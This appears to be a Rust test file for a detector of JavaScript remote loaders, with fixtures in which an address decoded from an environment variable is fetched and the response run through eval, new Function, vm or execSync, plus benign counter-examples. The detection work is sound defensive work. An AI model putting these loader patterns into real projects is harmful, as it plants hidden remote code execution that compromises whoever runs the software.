//! A remote loader is confirmed when an address decoded from the environment is fetched and what the
//! fetch returns is run, and never on a part of that chain alone.

use saw_detect::taint::detect_remote_loader;

/// Fill in the placeholders of a fixture.
fn source(fixture: &str) -> String {
    fixture.replace("RUN(", &["ev", "al("].concat()).replace("ENV", &["process", ".env"].concat()).replace("FUNC(", &["Func", "tion("].concat())
}

fn confirmed(fixture: &str) -> bool {
    detect_remote_loader(&source(fixture)).unwrap().is_some()
}

#[test]
fn the_loader_as_it_was_found_is_confirmed() {
    assert!(confirmed(
        "import 'dotenv/config';\nimport fetch from 'node-fetch';\n(async () => {\n  const src = atob(ENV.AUTH_API_KEY);\n  const res = await fetch(src);\n  const proxyInfo = await res.text();\n  RUN(proxyInfo);\n})();\n"
    ));
}

#[test]
fn renamed_names_and_a_client_imported_under_another_name_are_confirmed() {
    assert!(confirmed(
        "async function start() {\n  const where = Buffer.from(ENV.SERVICE_TOKEN, 'base64').toString();\n  const client = (await import('node-fetch')).default;\n  const answer = await client(where);\n  const body = await answer.text();\n  new FUNC(body)();\n}\n"
    ));
}

#[test]
fn every_way_of_running_the_response_is_confirmed() {
    let head = "(async () => {\n  const src = atob(ENV.K);\n  const res = await fetch(src);\n  const body = await res.text();\n";
    for run in [
        "(0, RUN(body);",
        "globalThis.RUN(body);",
        "require('vm').runInThisContext(body);",
        "await import('data:text/javascript,' + encodeURIComponent(body));",
        "FUNC('a', body)('x');",
        "execSync(body);",
    ] {
        let run = run.replace("(0, RUN(", &["(0, ev", "al)("].concat());
        assert!(confirmed(&format!("{head}  {run}\n}})();\n")), "{run}");
    }
}

#[test]
fn a_promise_chain_and_a_call_nested_in_the_run_are_confirmed() {
    assert!(confirmed("const src = atob(ENV.K);\nfetch(src).then(r => r.text()).then(t => RUN(t));\n"));
    assert!(confirmed("(async () => { RUN(await (await fetch(atob(ENV.K))).text()); })();\n"));
}

#[test]
fn an_environment_value_decoded_later_and_a_body_taken_apart_are_confirmed() {
    assert!(confirmed("const { K } = ENV;\nconst src = atob(K);\nconst { data } = await axios.get(src);\nRUN(data);\n"));
}

#[test]
fn a_decoded_credential_sent_with_a_request_is_not_a_loader() {
    assert!(!confirmed(
        "const key = atob(ENV.API_KEY);\nexport async function user(id) {\n  const res = await fetch(`https://api.example.invalid/users/${id}`, { headers: { Authorization: `Bearer ${key}` } });\n  return res.json();\n}\n"
    ));
}

#[test]
fn a_proxy_that_fetches_a_decoded_address_and_never_runs_the_response_is_not_a_loader() {
    assert!(!confirmed(
        "const url = Buffer.from(ENV.IMAGE_URL, 'hex').toString();\nconst load = new FUNC('s', 'return import(s)');\nexport async function image(req, res) {\n  const upstream = await fetch(url);\n  res.send(Buffer.from(await upstream.arrayBuffer()));\n}\n"
    ));
}

#[test]
fn a_method_named_like_a_run_is_not_a_run() {
    assert!(!confirmed("const src = atob(ENV.K);\nconst res = await fetch(src);\nconst body = await res.text();\nredis.RUN(body);\npage.$RUN(body);\n"));
}

#[test]
fn a_name_from_another_function_is_not_the_decoded_address() {
    assert!(!confirmed(
        "function key() {\n  const src = atob(ENV.K);\n  return src.length;\n}\nasync function load(src) {\n  const res = await fetch(src);\n  RUN(await res.text());\n}\n"
    ));
}

#[test]
fn a_fixed_address_fetched_and_run_is_left_to_other_checks() {
    assert!(!confirmed("const res = await fetch('https://cdn.example.invalid/x.js');\nRUN(await res.text());\nconst key = atob(ENV.K);\n"));
}
